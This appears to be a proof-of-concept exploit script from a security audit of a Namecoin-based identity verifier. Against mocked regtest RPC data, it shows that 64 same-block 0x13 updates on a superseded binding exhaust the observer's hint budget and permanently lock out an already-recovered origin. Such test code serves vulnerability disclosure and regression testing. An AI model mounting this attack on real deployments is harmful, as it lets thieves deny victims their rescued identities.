#!/usr/bin/env python3
"""PoC for P2-S3-03 (Class I — BLOCKER Second-Order Adapter Exploit):
`ColdNamecoinObserver` (`tools/nc_rpc_adapter.py:2446-2530, 2655`) Step 4b `0x13` Discovery
Retroactively & Permanently Bricks Already-Rescued `0x0c` Origins With `CHAIN_UNHEALTHY`
Via Just 64 Same-Block Consented `0x13` Updates on Dead Superseded `B_1`!

Proves LIVE against unmodified `ColdNamecoinObserver.build_chain_view` (default `max_hint_names=64`)
+ `Tier1Verifier.verify_origin_and_status` (strict Draft 2020-12 Schema Validation ON!):
  1. Negative Control (Before Attack): Victim has ALREADY completed a 100% lawful `0x0c`
     emergency recovery rescuing their origin from compromised `B_1` onto clean `B_2` (`seq=2`).
     `ColdNamecoinObserver.build_chain_view(wire_objects=[ob])` returns `node_reachable == True`
     and `Tier1Verifier.verify_origin_and_status` ADMITS `id/b2` (`seq == 2`)!
  2. Exploit (Retroactive Post-Recovery Bricking in ONE Block):
     Thief still holding **dead, already-superseded `B_1`** registers 64 cheap dummy names
     (`id/spam-00 .. id/spam-63`, each with a confirmed `NAME_FIRSTUPDATE` + `T_offer` output)
     and broadcasts **64 consented `0x13` updates on DEAD `B_1` in ONE SINGLE BLOCK** (h=390,
     STRICTLY AFTER `B_2` already promoted at h=359!).
  3. Because `ColdNamecoinObserver` Step 4b (`tools/nc_rpc_adapter.py:2425-2530`) scans EVERY
     `NAME_UPDATE` in `B_1`'s lineage without checking post-supersession dead `B_1`, ward state,
     overlapping windows, or `F-18`'s 16-attempt cap, all 64 pass `_resolve_actionable_tracked_0x13`,
     hitting `len(name_regs_view) >= max_hint_names` (64) at L2499 -> `rebind_budget_exhausted = True`
     -> `node_reachable = False` (L2655) -> `Tier1Verifier.verify_origin_and_status` PERMANENTLY
     REFUSES **`CHAIN_UNHEALTHY`** for every cold Tier-1 observer!
"""
from __future__ import annotations

import hashlib
import sys
from pathlib import Path
from typing import Any

REPO_ROOT = Path(__file__).resolve().parents[3]
sys.path.insert(0, str(REPO_ROOT / "tools"))

import seallink_ref as sl
from nc_rpc_adapter import ColdNamecoinObserver
from seallink_verifier import ALL_OPTIONAL_MODULES, ChainView, Tier1Verifier

RT_GENESIS = "0f9188f13cb7b2c71f2a335e3a4fc328bf5beb436012afca590b1a11466e2206"
FAKE_SIG = "30440220" + ("11" * 32) + "0220" + ("22" * 32) + "01"


def _h32(label: str) -> str:
    return hashlib.sha256(f"poc-p2-s3-03:{label}".encode()).hexdigest()


def _kp(seed: str) -> dict[str, Any]:
    sk = sl.deterministic_privkey(f"poc-p2-s3-03:{seed}")
    pk33 = sl.compressed_pubkey(sk)
    pol = {"kind": "key", "pk": pk33}
    spk_b, _ = sl.compile_script_policy(pol)
    return {"sk": sk, "pk33": pk33, "xonly": sl.xonly_pubkey(sk), "pol": pol, "spk_b": spk_b, "spk_hex": spk_b.hex()}


def main() -> None:
    tip_h = 400
    now = 1770000000

    def bh(h: int) -> str:
        return RT_GENESIS if h == 0 else _h32(f"blk-{h}")

    bh_to_h = {bh(h): h for h in range(0, tip_h + 1)}

    k_fee = _kp("fee")
    k_iss_o, k_iss_c = _kp("iss-o"), _kp("iss-c")
    k_b1, k_b2 = _kp("b1"), _kp("b2")
    k_bs, k_ss, k_rd, k_ra = _kp("bs"), _kp("ss"), _kp("rd"), _kp("ra")
    rs_pol = {"kind": "branch", "template": "both_of_2", "keys": sl.canonical_branch_pair(k_rd["pk33"], k_ra["pk33"])}
    rs_spk_b, rs_ws = sl.compile_script_policy(rs_pol)
    assert rs_ws is not None

    tx_cb, tx_fee = _h32("cb"), _h32("fee")
    tx_bs, tx_ss, tx_rs = _h32("bs"), _h32("ss"), _h32("rs")
    tx_iss_fu, tx_iss_u1 = _h32("iss-fu"), _h32("iss-u1")
    tx_b1_nn, tx_b1_fu, tx_b1_u1 = _h32("b1-nn"), _h32("b1-fu"), _h32("b1-u1")
    tx_b2_nn, tx_b2_fu, tx_b2_u1 = _h32("b2-nn"), _h32("b2-fu"), _h32("b2-u1")
    tx_oa, tx_bind, tx_rec = _h32("oa"), _h32("bind"), _h32("rec")

    iss_rpin = {"name": "id/iss", "owner_policy": k_iss_o["pol"], "registration": {"txid": tx_iss_fu, "vout": 0}, "role_policy": {"m": 1, "pks": [k_iss_c["xonly"]]}}
    orig_p = {
        "binding_seal": {"script_policy": k_bs["pol"], "txid": tx_bs, "vout": 0},
        "claims": {"intended_name": "id/b1", "intended_owner_policy": k_b1["pol"]},
        "genesis": RT_GENESIS, "issuer": iss_rpin, "network": "regtest", "origin_class": "organization",
        "name_recovery": {"arbiter_pk": k_ra["pk33"], "delay_blocks": 144, "disposer_pk": k_rd["pk33"], "mode": "dual_party_delayed", "recovery_seal": {"script_policy": rs_pol, "txid": tx_rs, "vout": 0}},
        "request_sha256": _h32("req"),
        "status_seal": {"script_policy": k_ss["pol"], "txid": tx_ss, "vout": 0},
        "subject_initial_key": k_b1["xonly"], "type": "seallink-origin/1",
    }
    orig_e = sl.sign_envelope(orig_p, [k_iss_c["sk"]])
    oid = sl.object_id(orig_p)
    b1_obj = {"binding_mode": "initial", "genesis": RT_GENESIS, "name": "id/b1", "network": "regtest", "origin_id": oid, "owner_policy": k_b1["pol"], "registration": {"txid": tx_b1_fu, "vout": 0}, "seq": 1, "type": "seallink-name-binding/1"}
    b2_obj = {"binding_mode": "recovery", "genesis": RT_GENESIS, "name": "id/b2", "network": "regtest", "next_recovery_policy": rs_pol, "next_recovery_vout": 1, "origin_id": oid, "owner_policy": k_b2["pol"], "registration": {"txid": tx_b2_fu, "vout": 0}, "seq": 2, "supersedes_binding_id": sl.object_id(b1_obj), "type": "seallink-name-binding/1"}
    ob = {"name_binding": b1_obj, "name_binding_txid": tx_bind, "origin": orig_e, "origin_anchor_txid": tx_oa, "recovery_bindings": [b2_obj]}

    v_iss = sl.jcs_encode({"link": {"cred": k_iss_c["xonly"]}})
    v_oid = sl.jcs_encode({"link": {"origin": oid}})

    def mk_tx(tid: str, h: int, vin: list[dict[str, Any]], vout: list[dict[str, Any]], ver: int = 2) -> dict[str, Any]:
        return {"txid": tid, "version": ver, "blockhash": bh(h), "confirmations": tip_h - h + 1, "vin": vin, "vout": vout}

    fee_in = {"txid": tx_fee, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_fee["pk33"]]}
    txs: dict[str, dict[str, Any]] = {
        tx_cb: mk_tx(tx_cb, 100, [{"coinbase": "0101"}], [{"n": 0, "value_sat": 500000, "scriptPubKey": {"hex": k_fee["spk_hex"]}}]),
        tx_fee: mk_tx(tx_fee, 140, [{"txid": tx_cb, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_fee["pk33"]]}], [{"n": n, "value_sat": 100000, "scriptPubKey": {"hex": k_fee["spk_hex"]}} for n in range(4)]),
        tx_bs: mk_tx(tx_bs, 150, [{**fee_in, "vout": 1}], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": k_bs["spk_hex"]}}]),
        tx_ss: mk_tx(tx_ss, 150, [{**fee_in, "vout": 2}], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": k_ss["spk_hex"]}}]),
        tx_rs: mk_tx(tx_rs, 150, [{**fee_in, "vout": 3}], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": rs_spk_b.hex()}}]),
        tx_iss_fu: mk_tx(tx_iss_fu, 195, [], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", k_iss_o["spk_b"], name=b"id/iss", rand=b"\x01" * 20, value=v_iss).hex()}}], 0x7100),
        tx_iss_u1: mk_tx(tx_iss_u1, 197, [{"txid": tx_iss_fu, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_iss_o["pk33"]]}], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", k_iss_o["spk_b"], name=b"id/iss", value=v_iss).hex()}}], 0x7100),
        tx_oa: mk_tx(tx_oa, 198, [fee_in], [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": sl.encode_opreturn(0x09, sl.content_addr(orig_e)).hex()}}]),
        tx_b1_nn: mk_tx(tx_b1_nn, 185, [], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_NEW", k_b1["spk_b"], hash20=sl.hash160(b"\x02" * 20 + b"id/b1")).hex()}}], 0x7100),
        tx_b1_fu: mk_tx(tx_b1_fu, 200, [{"txid": tx_b1_nn, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_b1["pk33"]]}], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", k_b1["spk_b"], name=b"id/b1", rand=b"\x02" * 20, value=v_oid).hex()}}], 0x7100),
        tx_b1_u1: mk_tx(tx_b1_u1, 202, [{"txid": tx_b1_fu, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_b1["pk33"]]}], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", k_b1["spk_b"], name=b"id/b1", value=v_oid).hex()}}], 0x7100),
        tx_bind: mk_tx(tx_bind, 204, [{"txid": tx_bs, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_bs["pk33"]]}], [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": sl.encode_opreturn(0x0c, sl.object_id(b1_obj), reg_txid_hex=tx_b1_fu, reg_vout=0).hex()}}]),
        tx_b2_nn: mk_tx(tx_b2_nn, 200, [], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_NEW", k_b2["spk_b"], hash20=sl.hash160(b"\x03" * 20 + b"id/b2")).hex()}}], 0x7100),
        tx_b2_fu: mk_tx(tx_b2_fu, 212, [{"txid": tx_b2_nn, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_b2["pk33"]]}], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", k_b2["spk_b"], name=b"id/b2", rand=b"\x03" * 20, value=v_oid).hex()}}], 0x7100),
        tx_rec: mk_tx(tx_rec, 215, [{"txid": tx_rs, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": ["", FAKE_SIG, FAKE_SIG, rs_ws.hex()]}], [{"n": 0, "value_sat": 0, "scriptPubKey": {"hex": sl.encode_opreturn(0x0c, sl.object_id(b2_obj), reg_txid_hex=tx_b2_fu, reg_vout=0).hex()}}, {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": rs_spk_b.hex()}}]),
    }
    # Keep id/b2 renewed across regtest name_expiry_blocks=30 from h=212 -> 395
    prev_b2 = tx_b2_fu
    b2_nh = [{"txid": tx_b2_fu, "vout": 0, "height": 212}]
    for k, h_rn in enumerate(range(235, 396, 25)):
        tid_rn = _h32(f"b2-rn-{k}")
        txs[tid_rn] = mk_tx(tid_rn, h_rn, [{"txid": prev_b2, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_b2["pk33"]]}], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", k_b2["spk_b"], name=b"id/b2", value=v_oid).hex()}}], 0x7100)
        b2_nh.append({"txid": tid_rn, "vout": 0, "height": h_rn})
        prev_b2 = tid_rn
    txs[tx_b2_u1] = mk_tx(tx_b2_u1, 398, [{"txid": prev_b2, "vout": 0, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_b2["pk33"]]}], [{"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", k_b2["spk_b"], name=b"id/b2", value=v_oid).hex()}}], 0x7100)
    b2_nh.append({"txid": tx_b2_u1, "vout": 0, "height": 398})

    nh_map: dict[str, list[dict[str, Any]]] = {
        "id/iss": [{"txid": tx_iss_fu, "vout": 0, "height": 195}, {"txid": tx_iss_u1, "vout": 0, "height": 197}],
        "id/b1": [{"txid": tx_b1_fu, "vout": 0, "height": 200}, {"txid": tx_b1_u1, "vout": 0, "height": 202}],
        "id/b2": b2_nh,
    }
    unspent = {(tx_ss, 0): k_ss["spk_hex"], (tx_rec, 1): rs_spk_b.hex(), (tx_iss_u1, 0): k_iss_o["spk_hex"], (tx_b1_u1, 0): k_b1["spk_hex"], (tx_b2_u1, 0): k_b2["spk_hex"]}

    def make_rpc(txs_d: dict[str, Any], nh_d: dict[str, Any], unsp_d: dict[tuple[str, int], str]) -> Any:
        def _rpc(m: str, *a: Any) -> Any:
            if m == "getblockchaininfo":
                return {"chain": "regtest", "blocks": tip_h, "headers": tip_h, "bestblockhash": bh(tip_h), "initialblockdownload": False, "mediantime": now - 600, "time": now}
            if m == "getindexinfo":
                return {"txindex": {"synced": True, "best_block_height": tip_h}}
            if m == "getrawmempool":
                return []
            if m == "getblockhash":
                return bh(int(a[0]))
            if m == "getblockheader":
                hh = bh_to_h[a[0]]
                return {"hash": a[0], "height": hh, "confirmations": tip_h - hh + 1, "time": now - (tip_h - hh) * 600, "mediantime": now - (tip_h - hh) * 600 - 300}
            if m == "getblock":
                hh = bh_to_h[a[0]]
                btxs = [td if (len(a) > 1 and a[1] == 2) else t for t, td in txs_d.items() if td["blockhash"] == a[0]]
                return {"hash": a[0], "height": hh, "confirmations": tip_h - hh + 1, "time": now - (tip_h - hh) * 600, "mediantime": now - (tip_h - hh) * 600 - 300, "tx": btxs}
            if m == "getrawtransaction" and a[0] in txs_d:
                return txs_d[a[0]]
            if m == "gettxout":
                spk_u = unsp_d.get((a[0], int(a[1])))
                return {"confirmations": 5, "scriptPubKey": {"hex": spk_u}} if spk_u else None
            if m == "name_history":
                return nh_d.get(a[0], [])
            raise RuntimeError(f"unexpected RPC {m} {a}")
        return _rpc

    v = Tier1Verifier(
        pinned_network="regtest",
        pinned_genesis=RT_GENESIS,
        trusted_origin_issuer_pins=[{"name": "id/iss", "registration": {"txid": tx_iss_fu, "vout": 0}, "valid_from_height": 0}],
        enabled_modules=ALL_OPTIONAL_MODULES,
        enforce_schemas=True,
        require_jsonschema=True,
    )

    # 1. Negative Control: Before thief's dead-B_1 spam, ColdNamecoinObserver + Tier1Verifier cleanly ADMIT rescued id/b2!
    rpc_clean = make_rpc(txs, nh_map, unspent)
    obs_clean = ColdNamecoinObserver(rpc_clean, [("peer-a", rpc_clean)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_clean = obs_clean.build_chain_view(wire_objects=[ob])
    assert cv_clean["node_reachable"] is True
    st_ok, err_ok = v.verify_origin_and_status(ob, ChainView(cv_clean))
    assert err_ok is None and st_ok is not None and st_ok["binding"]["name"] == "id/b2" and st_ok["binding"]["seq"] == 2, (st_ok, err_ok)
    print("[PASS] Negative control: already-rescued id/b2 (seq=2) verifies cleanly via ColdNamecoinObserver -> ADMIT!")

    # 2. Exploit: Thief holding DEAD, ALREADY-SUPERSEDED B_1 registers 64 cheap dummy names
    #    (id/spam-00 .. id/spam-63) and broadcasts 64 consented 0x13 updates on DEAD B_1 in ONE block (h=390,
    #    STRICTLY AFTER B_2 already promoted at h=359!). Default max_hint_names=64!
    k_sp = _kp("spam-key")
    prev_b1_tx, prev_b1_vout = tx_b1_u1, 0
    unspent.pop((tx_b1_u1, 0), None)
    for i in range(64):
        snm = f"id/spam-{i:02d}"
        s_fu = _h32(f"spam-fu-{i}")
        s_13 = _h32(f"b1-dead-13-{i}")
        # Dummy name NAME_FIRSTUPDATE at h=380 with consent output at vout=1 matching trailing SPK!
        txs[s_fu] = mk_tx(
            s_fu, 380, [],
            [
                {"n": 0, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_FIRSTUPDATE", k_sp["spk_b"], name=snm.encode(), rand=bytes([i]) * 20, value=b"{}").hex()}},
                {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": k_sp["spk_hex"]}},
            ],
            0x7100,
        )
        nh_map[snm] = [{"txid": s_fu, "vout": 0, "height": 380}]
        # Consented 0x13 on DEAD superseded B_1 at h=390 (ALL 64 in ONE block, 31 blocks AFTER B_2 promoted!)
        f13_sp = sl.encode_opreturn(0x13, _h32(f"sp-cand-{i}"), b2_reg_txid_hex=s_fu, b2_reg_vout=0, delay_blocks=144).hex()
        txs[s_13] = mk_tx(
            s_13, 390,
            [
                {"txid": prev_b1_tx, "vout": prev_b1_vout, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_b1["pk33"]]},
                {"txid": s_fu, "vout": 1, "scriptSig": {"hex": ""}, "txinwitness": [FAKE_SIG, k_sp["pk33"]]},
            ],
            [
                {"n": 0, "value_sat": 0, "scriptPubKey": {"hex": f13_sp}},
                {"n": 1, "value_sat": 1000, "scriptPubKey": {"hex": sl.encode_name_output("NAME_UPDATE", k_b1["spk_b"], name=b"id/b1", value=b"{}").hex()}},
            ],
            0x7100,
        )
        nh_map["id/b1"].append({"txid": s_13, "vout": 1, "height": 390})
        prev_b1_tx, prev_b1_vout = s_13, 1
    unspent[(prev_b1_tx, 1)] = k_b1["spk_hex"]

    rpc_atk = make_rpc(txs, nh_map, unspent)
    obs_atk = ColdNamecoinObserver(rpc_atk, [("peer-a", rpc_atk)], network="regtest", clock_mode="regtest_deterministic", allow_local_clock_for_testing=True)
    cv_atk = obs_atk.build_chain_view(wire_objects=[ob])  # default max_hint_names=64!
    assert cv_atk["node_reachable"] is False, cv_atk["node_reachable"]
    st_atk, err_atk = v.verify_origin_and_status(ob, ChainView(cv_atk))
    assert st_atk is None and err_atk == "CHAIN_UNHEALTHY", (st_atk, err_atk)
    print(f"[EXPLOIT CONFIRMED] Just 64 same-block consented 0x13 updates on DEAD already-superseded B_1 (after B_2 already promoted!) exhaust ColdNamecoinObserver max_hint_names=64 -> node_reachable=False -> Tier1Verifier PERMANENTLY REFUSES {err_atk} on rescued id/b2!")
    print("ALL P2-S3-03 ASSERTIONS PASSED (Class I — BLOCKER).")


if __name__ == "__main__":
    main()
